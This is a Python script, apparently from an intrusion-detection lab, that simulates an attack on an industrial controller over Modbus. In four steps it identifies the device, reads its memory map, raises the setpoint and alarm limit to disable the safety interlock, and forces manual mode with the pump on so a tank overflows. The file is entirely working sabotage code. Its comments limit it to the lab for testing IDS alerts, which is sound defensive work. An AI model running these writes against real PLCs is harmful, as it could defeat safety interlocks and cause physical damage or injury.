"""
Simulação de ataque a partir de uma máquina não autorizada na rede OT.

Etapas (cada uma deve gerar alerta no IDS):
  1. reconhecimento: identificação do dispositivo (função 43/14)
  2. leitura do mapa de memória
  3. sabotagem: setpoint em 100%, limite de alarme em 120% (desativa o intertravamento)
  4. modo manual + bomba forçada ligada -> transbordo do tanque

Uso: python attack.py [etapa]   (sem argumento, roda todas)
AVISO: use apenas neste laboratório. Nunca rode contra equipamentos reais.
"""

import os
import sys
import time

from pymodbus.client import ModbusTcpClient

PLC_HOST = os.environ.get("PLC_HOST", "172.28.0.20")
PLC_PORT = int(os.environ.get("PLC_PORT", "502"))
SOURCE = os.environ.get("SOURCE_IP")  # opcional: IP de origem (testes locais)

HR_SETPOINT, HR_ALARM_LIMIT = 1, 2
C_PUMP, C_MANUAL = 0, 2


def banner(msg: str) -> None:
    print(f"\n{'=' * 60}\n[ATAQUE] {msg}\n{'=' * 60}")


def connect() -> ModbusTcpClient:
    kwargs = {"source_address": (SOURCE, 0)} if SOURCE else {}
    client = ModbusTcpClient(PLC_HOST, port=PLC_PORT, **kwargs)
    client.connect()
    return client


def step1_recon(client: ModbusTcpClient) -> None:
    banner("Etapa 1 - Reconhecimento (device identification, func 43)")
    from pymodbus.mei_message import ReadDeviceInformationRequest

    rr = client.execute(ReadDeviceInformationRequest(slave=1))
    print(f"  resposta: {getattr(rr, 'information', rr)}")


def step2_read_map(client: ModbusTcpClient) -> None:
    banner("Etapa 2 - Leitura do mapa de memoria")
    hr = client.read_holding_registers(0, count=4, slave=1)
    co = client.read_coils(0, count=3, slave=1)
    print(f"  holding registers: {getattr(hr, 'registers', hr)}")
    print(f"  coils: {getattr(co, 'bits', co)}")


def step3_sabotage_setpoint(client: ModbusTcpClient) -> None:
    banner("Etapa 3 - Sabotagem: escrita nao autorizada em registradores")
    # eleva o setpoint ao maximo e empurra o limite de alarme para alem do transbordo,
    # desativando na pratica o intertravamento de seguranca
    client.write_register(HR_SETPOINT, 100, slave=1)
    client.write_register(HR_ALARM_LIMIT, 120, slave=1)
    print("  setpoint=100%  limite_alarme=120% (intertravamento neutralizado)")


def step4_force_pump(client: ModbusTcpClient) -> None:
    banner("Etapa 4 - Forca modo manual e liga a bomba (provoca transbordo)")
    client.write_coil(C_MANUAL, True, slave=1)
    client.write_coil(C_PUMP, True, slave=1)
    print("  modo_manual=ON  bomba=ON -> tanque vai transbordar")


STEPS = {
    "1": step1_recon,
    "2": step2_read_map,
    "3": step3_sabotage_setpoint,
    "4": step4_force_pump,
}


def main() -> None:
    client = connect()
    if not client.connected:
        print(f"[ATAQUE] nao foi possivel conectar em {PLC_HOST}:{PLC_PORT}")
        sys.exit(1)

    selected = sys.argv[1:] or ["1", "2", "3", "4"]
    for key in selected:
        fn = STEPS.get(key)
        if fn:
            fn(client)
            time.sleep(1.5)
        else:
            print(f"[ATAQUE] etapa desconhecida: {key}")
    client.close()
    print("\n[ATAQUE] concluido. Verifique os alertas em logs/fast.log")


if __name__ == "__main__":
    main()
